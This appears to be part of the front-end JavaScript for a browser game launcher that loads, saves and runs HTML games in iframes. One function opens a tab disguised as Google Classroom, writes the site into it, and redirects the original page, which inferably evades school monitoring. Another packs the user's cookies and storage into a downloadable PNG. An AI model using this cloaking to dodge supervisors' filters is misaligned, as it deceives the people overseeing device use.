                    fileInputCreateButton(fileName, fileBlob, tempFileCheckbox.checked);
                }

                return;
            }

            return;
        });

        await Promise.all(readPromises);

        console.log(readPromises);

    } else {
        console.log('No files selected.');
    }
});

 var coverImages = {};





window.onbeforeunload = function(event){
	event.preventDefault();
	event.returnValue = true;
    if (!db) return;

     const tx = db.transaction("filesTemp", "readwrite");
    const store = tx.objectStore("filesTemp");

     store.clear();

    tx.oncomplete = () => console.log("Temp files cleared on tab close.");
    tx.onerror = e => console.error("Error clearing temp files:", e.target.error);
};

var isHovering = false;

var hoveringFile = null;
var savedFileNames = [];
var deletedFileNames = [];
var blacklistedFileNames = [];



var loadedSavedFileNames = [];

var hasWarnedFileStorage = false;

if (divcontainer.style.display === "flex"){
	
}
else {


}
let savedFiles = [];
saveButton.onclick = async function () {
	let clicked = clickedFile;
	if (savedFiles.includes(clicked)) return;
	menu.style.display = 'none';
	const el = importDivcontainer.querySelector(`[data-name="${clicked}"]`) || divcontainer.querySelector(`[data-name="${clicked}"]`);
	const elButton = el.querySelector("button");
	const bg = getComputedStyle(elButton).backgroundImage;
	const fileImageURL = bg.match(/^url\(["']?(.*?)["']?\)$/)?.[1];
	let fileImage = null;
	
	if (fileImageURL){
		const response = await fetch(fileImageURL);
		fileImage = await response.blob();
	
    }

    
    
	let fileData;
	let getStoreCount = 0;
	
	async function getStore() {
		const result = await new Promise((resolve, reject) => {
			const tx = db.transaction("filesTemp", "readonly");
			const store = tx.objectStore("filesTemp");

			const req = store.get(clicked);

			req.onsuccess = () => resolve(req.result);
			req.onerror = () => reject(req.error);
		});

		if (result) {
			fileData = result;
			return;
		}

		fileData = defaultFiles.find(f => f.name === clicked);

		if (fileData) return;

		const part = gv2[clicked];

		if (part) {
			
			
				await loadZip(part, clicked, "save file");
			

			getStoreCount++;

			if (getStoreCount > 1) {			
				return;
			}

			return getStore();
		}
	}

	await getStore();
	
	

		if (!fileData){
			showMessage("Saving file failed. Please try again.", "error")
			saveButton.autoSave = false;
			return;
		}
         

        const tx = db.transaction(["filesTemp", "filesSaved"], "readwrite");
        const savedStore = tx.objectStore("filesSaved");
		
		

        

			fileImage ? fileData.imageCover = fileImage : null;
			savedStore.put(fileData, clicked);
	

        totalStorage += fileData.data.size;

        const totalMB = (totalStorage / (1024 * 1024)).toFixed(2);
        storageDiv.textContent = "Saved Storage: " + totalMB + " MB";
		
        showMessage("Saved: " + clicked);
		savedFiles.push(clicked);
		saveButton.autoSave = false;
		
		const isLoading = !!el?.querySelector(':scope > .__loading_overlay');
		if (isLoading) {
			toggleLoading(document.querySelector(`[data-name="${clicked}"]`));
		}

        
		
		clickedFile = null;
		
		el.oncontextmenu = e => e.preventDefault();

    
	
	

};
deleteButton.addEventListener("click", async function() {
	menu.style.display = 'none';
    if (!clickedFile) return;

    let clicked = clickedFile;
    
    deletedFileNames.push(clicked);

   
    const tx = db.transaction(["filesSaved", "filesTemp"], "readwrite");

    const savedStore = tx.objectStore("filesSaved");
    const tempStore = tx.objectStore("filesTemp");

    
    const reqSaved = savedStore.delete(clicked);
    reqSaved.onsuccess = () => {
        console.log("File deleted from saved:", clicked);

        
        
    };

    
    /*const reqTemp = tempStore.delete(clicked);
    reqTemp.onsuccess = () => {
        console.log("File deleted from temp:", clicked);
    };*/

    tx.oncomplete = () => {
         
        const btn = savedDivcontainer.querySelector(`[data-name="${clicked}"]`)
        if (btn) btn.remove();
        loadedSavedFileNames = loadedSavedFileNames.filter(f => f !== clicked);
		savedFiles =  savedFiles.filter(f => f !== clicked);
        clicked = null;
		clickedFile = null;
		//countDiv.textContent = "Loaded Content: " + divcontainer.children.length;
    };
});


deleteAllSaves.addEventListener("click", async function(){
	const tx = db.transaction(['filesSaved'], 'readwrite');

	tx.objectStore('filesSaved').clear();
	

	tx.oncomplete = () => {
		showMessage("All saved files deleted");
		savedDivcontainer.replaceChildren();
		savedFiles = [];
		loadedSavedFileNames = [];
		divcontainer.querySelectorAll("div").forEach(f => {
			f.oncontextmenu = function(e) {
				e.preventDefault();
				clickedFile = e.currentTarget.dataset.name;
				menu.style.left = `${e.clientX + window.scrollX}px`;
				menu.style.top = `${e.clientY + window.scrollY}px`;
				menu.style.display = "block";
    };
		});
	};

	tx.onerror = () => {
		showMessage('Failed to delete saved files', 'error');
	};
});






var progress = 0;



async function loadZip(x, origFile, action) {

   let zip = null;

    try {

	let u = f.filter(v => v.includes(x)).join("");

	let bucket = u.split("/").at(-2)

	u = testUrl.replace("{BUCKET}", bucket) + x;

	if (!usedU.includes(u)){
		action !== "save file" ? loadingG.style.display = "flex" : toggleLoading(document.querySelector(`[data-name="${origFile}"]`))

		/* fast path: persistent cache -> worker unzip (native inflate) -> blobs.
		   Falls back to the original JSZip path on old browsers. */
		const game = await FAST.ensureGame(x, u);

		if (!game){
			action !== "save file" ? loadingG.style.display = "none" : toggleLoading(document.querySelector(`[data-name="${origFile}"]`))
			showMessage("Failed to fetch", "error");
			return;
		}

		usedU.push(u);
		FAST.pushRecent(x);

		for (const [gameName, fileBlob] of game) {
			if (tempFileCheckbox.checked){
			const tx = db.transaction("filesTemp", "readwrite");
	const store = tx.objectStore("filesTemp");

		store.put({
		name: gameName,
		data: fileBlob,
		type: fileBlob.type
		});

		}

		else {
			defaultFiles.push({
				name: gameName,
				data: fileBlob,
				type: fileBlob.type
			})
		}
		}

		zip = null;
	}

	if (action !== "save file") {

    function openDefaultFile() {
        let fileData = defaultFiles.find(f => f.name === origFile);

        if (fileData) {
            openHtml(fileData.data, false, origFile);
			fileData = null;
        }
		
		else {
			showMessage("File not found. Refresh the page and try again.", "error");
		}
    }

    
    if (!tempFileCheckbox.checked) {
        openDefaultFile();
        return;
    }

    try {
        const tx = db.transaction("filesSaved", "readonly");
        const store = tx.objectStore("filesSaved");
        const req = store.get(origFile);

        req.onsuccess = function () {
            if (req.result) {
                openHtml(req.result.data, false, origFile);
                return;
            }

            
            try {
                const tx2 = db.transaction("filesTemp", "readonly");
                const store2 = tx2.objectStore("filesTemp");
                const req2 = store2.get(origFile);

                req2.onsuccess = function () {
                    if (req2.result) {
                        openHtml(req2.result.data, false, origFile);
                    } else {
                        openDefaultFile();
                    }
                };

                req2.onerror = openDefaultFile;

            } catch {
                openDefaultFile();
            }
        };

        req.onerror = openDefaultFile;

    } catch {
        openDefaultFile();
    }
}
	else {
		loadingG.style.display = "none";
	}
        
		
    } catch (err) {
        console.error(err);
        action !== "save file" ? loadingG.style.display = "none" : toggleLoading(document.querySelector(`[data-name="${origFile}"]`))
      
    }
	
	
}


 

async function openHtml(blob, tempBlob, fileName) {
      let content = await blob.text();
      openGameHtml(content, fileName);
}

/* v1.4: shared game shell, also used by JS13K and My Games entries */
async function openGameHtml(content, fileName) {
	 loadingG.style.display = "none";

	 document.documentElement.style.overflow = "hidden";

    
    const elements = document.body.getElementsByTagName('*');
    //for (let i = 0; i < elements.length; i++) elements[i].style.display = 'none';
    let iframe = document.createElement("iframe");
	iframe.className = "iframe";
	
	

    document.body.appendChild(iframe);
	
	

    await iframePatch(iframe);

    
	
	
    
	
	
	
	
    
    let doc = iframe.contentDocument || iframe.contentWindow.document;
	
	
	

    doc.open();
    doc.write(content);
    doc.close();
	
	
	
	
	iframe.contentWindow.focus();

    frameDB = false;

    topBar.style.display = "flex";
	
	refreshButton.onclick = async function() {
		iframe.remove();
		
		iframe = document.createElement("iframe");
		iframe.className = "iframe";
		
		document.body.appendChild(iframe);
		await iframePatch(iframe);
		

		doc = iframe.contentWindow.document;

		doc.open();
		doc.write(content);
		doc.close();
	
	
	};
  
    fullscreenButton.onclick = () => doc.body.requestFullscreen();
	
    backButton.onclick = () => {
        iframe.remove();
		topBar.style.display = "none";
		document.documentElement.style.overflow = "visible";
        
    };
	
	downloadButton.onclick = () => {
		const blob = new Blob([content], { type: 'text/html' });
		const url = URL.createObjectURL(blob);
		const a = document.createElement('a');
		a.href = url;
		a.download = fileName;
		document.body.appendChild(a);
		a.click();
		a.remove();
		URL.revokeObjectURL(url);
	}
}

// Original no-op encoded comment removed during deobfuscation.


function loadFiles() {

	let savedTotalStorage = 0;
	
  const tx = db.transaction("filesSaved", "readonly");
const store = tx.objectStore("filesSaved");
  const req = store.getAll();

  req.onsuccess = e => {
    const files = e.target.result;
    files.forEach((f,index) => {
		savedTotalStorage += f.data.size;
		
	  if (loadedSavedFileNames.includes(f.name)) return;
	  
      loadedSavedFileNames.push(f.name)
      
      
      
      
	  if (!coversOn) hideCovers();
	  
      

        
      
      var wrapper = document.createElement("div");
		wrapper.dataset.name = f.name;
		wrapper.className = "button-wrapper";
		savedDivcontainer.appendChild(wrapper);
		var button = document.createElement("button");
		button.className = "button";
		
		if (f.imageCover){
			button.style.backgroundImage = "url(" + URL.createObjectURL(f.imageCover) + ")";
		}
		
		wrapper.appendChild(button);
		var span = document.createElement("span");
		span.textContent = g_Names[f.name] || f.name;
		wrapper.appendChild(span);
		
		
		
		
		wrapper.onclick = () => {
			const tx = db.transaction("filesSaved", "readonly");
			const store = tx.objectStore("filesSaved");
			const req = store.get(wrapper.dataset.name);

			req.onsuccess = () => {
				if (req.result) {
					loadingG.style.display = "flex";
					openHtml(req.result.data, false, req.result.name);
				}
			};
			req.onerror = () => showMessage("Failed to find saved file. Refresh the page and try again.", "error");
		};
		
		wrapper.oncontextmenu = function(e) {
			e.preventDefault();
			clickedFile = e.currentTarget.dataset.name;
			menu.style.left = `${e.clientX + window.scrollX}px`;
			menu.style.top = `${e.clientY + window.scrollY}px`;
	  
	  
			menu.style.display = 'block';
		};
      //countDiv.textContent = "Loaded Content: " + divcontainer.children.length;
      
      
    });
	sortSaveButtons()
	totalStorage = savedTotalStorage;
    var totalMB = (totalStorage / (1024 * 1024)).toFixed(2);
    storageDiv.textContent = "Saved Storage: " + totalMB + " MB";
  };
  
}

collectionFilesAction.classList.toggle("active"); saveButton.style.display = "block"; deleteButton.style.display = "none";
function showSection(section, action) {
	const sections = [divcontainer, savedContainer, importContainer, settingsContainer];
	const actions = [collectionFilesAction, savedFilesAction, importFilesAction, settingsAction];

	sections.forEach(x => x.style.display = x === section ? "flex" : "none");
	actions.forEach(x => x.classList.toggle("active", x === action));

	/* v1.4: game control bar only visible in the Collection view */
	const gamesBar = document.getElementById("games-control-bar");
	if (gamesBar) gamesBar.style.display = section === divcontainer ? "flex" : "none";

	saveButton.style.display = section === savedContainer ? "none" : "block";
	deleteButton.style.display = section === savedContainer ? "block" : "none";
}

collectionFilesAction.onclick = () => showSection(divcontainer, collectionFilesAction);
savedFilesAction.onclick = () => {showSection(savedContainer, savedFilesAction), loadFiles()}
importFilesAction.onclick = () => showSection(importContainer, importFilesAction);
settingsAction.onclick = () => !window.location.href.startsWith("blob:") ? showSection(settingsContainer, settingsAction) : showMessage("Can't load settings in blob:", "error");

function sortButtons() {
  const buttons = Array.from(divcontainer.querySelectorAll(".button-wrapper"));
  
 
  buttons.sort((a, b) => a.querySelector("span").textContent.localeCompare(b.querySelector("span").textContent));

  
  buttons.forEach(btn => divcontainer.appendChild(btn));
}
function sortSaveButtons() {
  const buttons = Array.from(savedDivcontainer.querySelectorAll(".button-wrapper"));
  
 
  buttons.sort((a, b) => a.querySelector("span").textContent.localeCompare(b.querySelector("span").textContent));

  
  buttons.forEach(btn => savedDivcontainer.appendChild(btn));
}

var coverBtn = document.getElementById("togglecovers");

/*coverBtn.onclick = function() {
	if (coversOn){
	coversOn = false;
		coverBtn.textContent = "Show Covers";
		hideCovers()
	}
	else {
	coversOn = true;
		coverBtn.textContent = "Hide Covers";
		showCovers()
	}
}
*/

let tabChooser = document.getElementById("new-tab-choose");



newTabCheckbox.addEventListener('change', (event) => {
  if (event.target.checked) {
	try {
	Array.from(document.getElementsByClassName("option-chooser")).forEach(f => {
		f.style.cursor = "default";
		Array.from(f.querySelectorAll("*")).forEach(g => g.style.pointerEvents = "auto");
	});
	tabChooser.style.backgroundColor = "#31478c";
	
    localStorage.setItem("tabCheckbox", true);
	localStorage.setItem("tabCheckbox-option", "about:blank");
	setNewTab()
	}
	catch {
		showMessage("Current page doesn't support local storage.", "warning");
	}
  } else {
	try {
	Array.from(document.getElementsByClassName("option-chooser")).forEach(f => {
		f.style.cursor = "not-allowed";
		Array.from(f.querySelectorAll("*")).forEach(g => g.style.pointerEvents = "none");
	});
	tabChooser.style.backgroundColor = "#616161";
    localStorage.setItem("tabCheckbox", null);
	localStorage.removeItem("tabCheckbox-option");
  }
  catch {
		showMessage("Current page doesn't support local storage.", "warning");
	}
	}
});


try {
if (localStorage.getItem("tabCheckbox-option")){

	Array.from(document.getElementsByClassName("option-chooser")).forEach(f => {
		f.style.cursor = "default";
		Array.from(f.querySelectorAll("*")).forEach(g => g.style.pointerEvents = "auto");
	});
	tabChooser.style.backgroundColor = "#31478c";
	newTabCheckbox.checked = true;
}

} catch {};

tabChooser.querySelectorAll('[name="storage-option"]').forEach(radio => {
	try {
	if (localStorage.getItem("tabCheckbox-option")){
		let savedChoosen = localStorage.getItem("tabCheckbox-option");
		if (savedChoosen === "about:blank" && radio.value === "option1") radio.checked = true;
		else if (savedChoosen === "blob:" && radio.value === "option2") radio.checked = true;
	}
	} catch {
	
	}
    radio.addEventListener('change', function() {
		if (!newTabCheckbox.checked) return;
		
        if (this.value === 'option1') {
            localStorage.setItem("tabCheckbox-option", "about:blank");
        } else if (this.value === 'option2') {
            localStorage.setItem("tabCheckbox-option", "blob:");
        }
    });
});

function setNewTab(){
	let tabChooserr = document.getElementById("new-tab-choose");

	let v, b;
	try {
	v = localStorage.getItem("tabCheckbox");
	b = localStorage.getItem("tabCheckbox-option");
	} catch {
		if (!window.location.href.startsWith("blob:")){
			showMessage("Can't access local storage.", "warning");
		}
		return;
	}
	if (v !== "null" && b){
		document.getElementById("new-tab-checkbox").checked = true;
		
		if (document.getElementById("running-new-tab")){
				Array.from(document.getElementsByClassName("option-chooser")).forEach(f => {
			f.style.cursor = "default";
			Array.from(f.querySelectorAll("*")).forEach(g => g.style.pointerEvents = "auto");
		});
		tabChooserr.style.backgroundColor = "#31478c";
		return;
		}

		
		if (b === "about:blank"){
			let iframe = document.createElement("iframe");
			iframe.srcdoc = `
			<html>
			<head>
			<style>
			#j {
			position: fixed;
			display: flex;
			z-index: 1000;
			color: white;
			text-align: center;
			justify-content: center;
			align-items: center;
			width: 100%;
			height: 100vh;
			font-weight: bold;
			font-size: 80px;
			cursor: pointer;
			top: 0;
			font-family: Verdana, Geneva, Tahoma, sans-serif;
			}
			</style>
			</head>
			<body>
			<div id = "j" onclick = "t()">OPEN NEW TAB</div>
			<script>
			function t(){
				let wi = window.open("https://classroom.google.com", "_blank");
				if (!wi || wi.closed || typeof wi.closed === 'undefined') {
					return;
				}
				let wiDoc = wi.document;
				wiDoc.open();
				wiDoc.write(decodeURIComponent(escape(atob('${siteHTML}'))));
				wiDoc.close();
				if (window.parent.self === window.parent.top){
					try {
					window.parent.onbeforeunload = null;
					} catch {};
					window.parent.location.href = "https://classroom.google.com";	
				}
				
			}
			t();
			<\/script>
			</body>
			</html>`;
			iframe.style.position = "fixed";
			iframe.style.width = "60%";
			iframe.style.height = "50%";
			iframe.style.border = "4px solid white";
			iframe.style.borderRadius = "20px";
			iframe.style.backgroundColor = "black";
			iframe.style.left = "50%";
			iframe.style.top = "50%";
			iframe.style.transform = "translate(-50%, -50%)";
			iframe.style.zIndex = "99999";
			iframe.style.transition = "background-color 0.3s ease";
			document.body.appendChild(iframe);
			iframe.addEventListener("mouseenter", () => iframe.style.backgroundColor = "#212121");
			iframe.addEventListener("mouseleave", () => iframe.style.backgroundColor = "black");
			

			const closeBtn = document.createElement("button");
			closeBtn.textContent = "X";

			Object.assign(closeBtn.style, {
				position: "fixed",
				left: "80%",
				top: "25%",
				transform: "translateY(-100%)",
				width: "70px",
				height: "70px",
				padding: "0",
				margin: "0",
				border: "4px solid #700901",
				background: "red",
				color: "white",
				fontSize: "20px",
				fontWeight: "bold",
				cursor: "pointer",
				zIndex: "100000"
			});

			document.body.appendChild(closeBtn);

			

			closeBtn.onclick = () => {
				iframe.remove();
				closeBtn.remove();
			};
			
			
		}
		else if (b === "blob:"){
			let blobSiteHTML = decodeURIComponent(escape(atob(siteHTML))).replace(
			"<body>",
			'<body><df-dedd id="new-tab-origin" hidden>' + location.href + '</df-dedd>'
			);
			let blob = new Blob([blobSiteHTML], {type:"text/html"});
			let blobUrl = URL.createObjectURL(blob);
			let j = document.getElementById("j")
			j.style.display = "flex";
			
			const closeBtn = document.createElement("button");
			closeBtn.textContent = "X";

			Object.assign(closeBtn.style, {
				position: "fixed",
				left: "80%",
				top: "25%",
				transform: "translateY(-100%)",
				width: "70px",
				height: "70px",
				padding: "0",
				margin: "0",
				border: "4px solid #700901",
				background: "red",
				color: "white",
				fontSize: "20px",
				fontWeight: "bold",
				cursor: "pointer",
				zIndex: "100000"
			});

			document.body.appendChild(closeBtn);

			

			closeBtn.onclick = () => {
				j.remove();
				closeBtn.remove();
			};
			
			blobWi = window.open(blobUrl);
			j.onclick = () => {
			
				
				
				if (blobWi && !blobWi.closed) blobWi.close();
				
				blobWi = window.open(blobUrl)
			
			};
			
		}
	}
	
	
}

window.addEventListener("message", function(e){


	if (e.source !== blobWi) return;
	if (location.href.startsWith("blob:")) return;
	
	if (e.data === "getParentStorage"){
	const data = {};

		for (let i = 0; i < localStorage.length; i++) {
			const key = localStorage.key(i);
			data[key] = localStorage.getItem(key);
		}
		
		blobWi.postMessage({type: "parentData", data: data}, "*");
		
		
		}
		
		else if (e.data?.type === "storage-set") {
        localStorage.setItem(e.data.key, e.data.value);
		
    }

    else if (e.data?.type === "storage-remove") {
        localStorage.removeItem(e.data.key);
		
    }

    else if (e.data?.type === "storage-clear") {
        
    }
});

async function iframePatch(e){(window.location.href.startsWith("about:")||window.location.href.startsWith("blob:"))&&e.contentWindow.eval('\n            const newurOriginalURL = window.URL;\n\n            window.URL = new Proxy(newurOriginalURL, {\n                construct(target, args) {\n                    if (!args[1] || args[1].startsWith("about:") || args[1].startsWith("blob:")) {\n                        args[1] = "https://example.com/";\n                    }\n                    return Reflect.construct(target, args);\n                }\n            });\n        '),window.location.href.startsWith("blob:")&&(e.contentWindow.eval('\n            const storageData = {};\n\n            const storage = {\n                getItem(key) {\n                    return Object.prototype.hasOwnProperty.call(storageData, key)\n                        ? storageData[key]\n                        : null;\n                },\n\n                setItem(key, value) {\n                    value = String(value);\n                    storageData[key] = value;\n                    parent.postMessage({ type: "storage-set", key, value }, "*");\n                },\n\n                removeItem(key) {\n                    delete storageData[key];\n                    parent.postMessage({ type: "storage-remove", key }, "*");\n                },\n\n                clear() {\n                    for (const key in storageData) delete storageData[key];\n                    parent.postMessage({ type: "storage-clear" }, "*");\n                },\n\n                key(index) {\n                    return Object.keys(storageData)[index] ?? null;\n                },\n\n                get length() {\n                    return Object.keys(storageData).length;\n                }\n            };\n\n            Object.defineProperty(window, "localStorage", {\n                configurable: true,\n                get: () => storage\n            });\n\n            window.addEventListener("message", e => {\n                if (e.data?.type === "storage-init" && e.origin === "null") {\n                    Object.assign(storageData, e.data.data);\n\n                    parent.postMessage({\n                        type: "storage-ready"\n                    }, "*");\n                }\n            });\n\n            Object.defineProperty(Document.prototype, "cookie", {\n                configurable: true,\n\n                get() {\n                    return "foo=bar; test=123";\n                },\n\n                set(value) {\n                    console.log("Dummy cookie set:", value);\n                }\n            });\n        '),await new Promise(t=>{let n=!0;function a(){n&&(n=!1,window.removeEventListener("message",r),window.removeEventListener("message",s),o.disconnect(),console.log("iframe removed - message handling deactivated"))}const o=new MutationObserver(function(){document.contains(e)||a()});function s(a){n&&"storage-ready"===a.data?.type&&a.source===e.contentWindow&&(console.log("storage-ready"),window.removeEventListener("message",s),t())}function r(t){if(n)return"parentData"===t.data?.type&&t.source===window.opener?(console.log("Got parent storage:",t.data.data),window.addEventListener("message",s),void e.contentWindow.postMessage({type:"storage-init",data:t.data.data},"*")):void("storage-set"!==t.data?.type&&"storage-remove"!==t.data?.type&&"storage-clear"!==t.data?.type||t.source!==e.contentWindow||(window.opener?.postMessage(t.data,"*")))}o.observe(document.documentElement,{childList:!0,subtree:!0}),window.addEventListener("message",r),document.contains(e)?window.opener?.postMessage("getParentStorage","*"):a()}))}


function hideCovers() {
	
    var buttons = divcontainer.querySelectorAll("button");
    for (let i = 0; i < buttons.length; i++) {
        buttons[i].style.backgroundSize = "0 0";
		buttons[i].style.width = "170px";
		buttons[i].style.height = "190px";
		buttons[i].style.alignItems = "center";
		 
    }
} 

function showCovers() {
	
    var buttons = divcontainer.querySelectorAll("button");
    for (let i = 0; i < buttons.length; i++) {
		buttons[i].style.width = "200px";
		buttons[i].style.height = "200px";
        buttons[i].style.backgroundSize = "cover";	
		buttons[i].style.alignItems = "flex-end";
    }
}

function placeTextInCanvas(parentSelector, text) {
    const parent = typeof parentSelector === "string"
        ? document.querySelector(parentSelector)
        : parentSelector;

    if (!parent || typeof parent.appendChild !== "function") return;

    const canvas = document.createElement("canvas");
    const ctx = canvas.getContext("2d");

    const font = "bold 15px Verdana, Geneva, Tahoma, sans-serif";
    const dpr = window.devicePixelRatio || 1;

    ctx.font = font;
    const width = Math.ceil(ctx.measureText(text).width) + 10;
    const height = 30;

    canvas.width = width * dpr;
    canvas.height = height * dpr;
    canvas.style.width = width + "px";
    canvas.style.height = height + "px";

    ctx.scale(dpr, dpr);
    ctx.font = font;
    ctx.fillStyle = "white";
    ctx.textBaseline = "middle";
    ctx.fillText(text, 5, height / 2);

    canvas.style.verticalAlign = "middle";

    parent.appendChild(canvas);
}

placeTextInCanvas('.option-chooser label[name="1"]', 'about:blank'); 
placeTextInCanvas('.option-chooser label[name="2"]', 'blob: URL'); 

function r(a) {
     
    const str = a.match(/.{1,2}/g)
        .map(h => String.fromCharCode(parseInt(h, 16)))
        .join("");

    
    try {
        return JSON.parse(str);
    } catch {
        return str;
    }
}


/*document.getElementById("fakebtn").onclick = () => {
    document.getElementById("importfile").click();
};*/


function showMessage(msg, type){
	var div = document.createElement("div");
	div.className = "message";
	
	
	if (type === "error"){
		div.style.backgroundColor = "#910f0f";
	}
	else if (type === "warning"){
		div.style.backgroundColor = "#91820f";
	}
	else {
		div.style.backgroundColor = "#4d4d4d";
	}
	
	div.textContent = msg;
	document.body.appendChild(div);
	div.addEventListener("animationend", function () { this.remove()});
}

let origTitle = document.title;
/* Browser-tab icon chooser removed from Pavio Arcade settings. */

function toggleLoading(element) {
    let overlay = element.querySelector(':scope > .__loading_overlay');

    if (overlay) {
        overlay.remove();

        element.style.position = element.dataset.__oldPosition || '';
        delete element.dataset.__oldPosition;

        return;
    }

    if (getComputedStyle(element).position === 'static') {
        element.dataset.__oldPosition = element.style.position;
        element.style.position = 'relative';
    }

    overlay = document.createElement('div');
    overlay.className = '__loading_overlay';

    Object.assign(overlay.style, {
        position: 'absolute',
        inset: '0',
        background: 'black',
        opacity: '0',
        zIndex: '999999',
        pointerEvents: 'auto',
        animation: '__loading_darkness 1.5s ease-in-out infinite'
    });

    // Prevent right-click on the overlay
    overlay.addEventListener('contextmenu', event => {
        event.preventDefault();
        event.stopPropagation();
    });

    element.appendChild(overlay);
}

const loadingstyle = document.createElement('style');
loadingstyle.textContent = `
@keyframes __loading_darkness {
    0%, 100% { opacity: 0; }
    50% { opacity: 0.6; }
}`;
document.head.appendChild(loadingstyle);


document.getElementById("auto-save-checkbox").addEventListener("change", function(e){
	try {
	if (e.target.checked){
		localStorage.setItem("auto-save-u", "true");
	}
	else {
		localStorage.setItem("auto-save-u", "false");
	}
	
	} catch {
		
	}
});

tempFileCheckbox.addEventListener("change", function(e){
	try {
	if (e.target.checked){
		localStorage.setItem("temp-u", "true");
	}
	else {
		localStorage.setItem("temp-u", "false");
	}
	
	} catch {
		
	}
});


const sections = [divcontainer, savedContainer, importContainer, settingsContainer];

	
const sideBar = document.getElementById('side-bar');
const hideButton = document.getElementById('hide-side-bar');

hideButton.style.position = 'fixed';
hideButton.style.top = '50%';
hideButton.style.transform = 'translateY(-50%)';
hideButton.style.width = '30px';
hideButton.style.height = '60px';
hideButton.style.cursor = 'pointer';
hideButton.style.backgroundColor = '#ffffff';
hideButton.style.color = "#40546b";
hideButton.style.fontWeight = "bold";
hideButton.style.fontSize = "20px";
hideButton.style.border = "1px solid #dce2e8";

function positionHideButton() {
    if (!sideBar.classList.contains('hidden')) {
        hideButton.style.left = sideBar.getBoundingClientRect().width + 'px';
    }
}

positionHideButton();
window.addEventListener('resize', positionHideButton);

hideButton.onclick = () => {
    const hidden = sideBar.classList.toggle('hidden');

    sideBar.style.transform = hidden ? 'translateX(-100%)' : '';

    hideButton.style.left = hidden
        ? '0px'
        : sideBar.getBoundingClientRect().width + 'px';

    hideButton.textContent = hidden ? '>' : '<';
	
	if (hidden){
		sections.forEach(x => x.style.marginLeft = "18px");
		const gamesBar = document.getElementById("games-control-bar"); if (gamesBar) gamesBar.style.marginLeft = "18px";
	
	}
	else {
		sections.forEach(x => x.style.marginLeft = "var(--content-left)");
		const gamesBar = document.getElementById("games-control-bar"); if (gamesBar) gamesBar.style.marginLeft = "var(--content-left)";
	}
};



document.getElementById("custom-menu").addEventListener("contextmenu", e => {e.preventDefault();e.target.click()});

document.getElementById("source").onclick = function(){window.location.href = "index.html";}

document.getElementById("saveData").onclick = async function() {const e={};e.cookies=document.cookie,e.localStorage={...localStorage},e.sessionStorage={...sessionStorage},showMessage("Downloading...");const o=Uint8Array.from(atob("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAusB9YyqZ4QAAAAASUVORK5CYII="),(e=>e.charCodeAt(0))),t=(new TextEncoder).encode(JSON.stringify(e)),n=new Blob([o,t],{type:"image/png"}),a=document.createElement("a");a.href=URL.createObjectURL(n),a.download=`Pavio_Arcade_Data_${Date.now()}.png`,document.body.appendChild(a),a.click(),document.body.removeChild(a)};document.getElementById("importfile").addEventListener("change",(async function(e){const o=e.target.files[0];if(!o)return;const t=new FileReader;t.onload=function(e){const o=new Uint8Array(e.target.result),t=[73,69,78,68,174,66,96,130];let n=-1;for(let e=0;e<o.length-t.length;e++){let a=!0;for(let n=0;n<t.length;n++)if(o[e+n]!==t[n]){a=!1;break}if(a){n=e+t.length;break}}if(-1===n)return void showMessage("Invalid PNG or no embedded data found", "error");const a=o.slice(n),r=(new TextDecoder).decode(a);let c;try{c=JSON.parse(r)}catch(e){return void showMessage("Invalid embedded JSON", "error")}if(c.cookies&&c.cookies.split(";").forEach((e=>{document.cookie=e.trim()})),c.localStorage){console.log("yay");for(const e in c.localStorage)localStorage.setItem(e,c.localStorage[e])}if(c.sessionStorage)for(const e in c.sessionStorage)sessionStorage.setItem(e,c.sessionStorage[e]);showMessage("Data loaded")},t.readAsArrayBuffer(o)}));

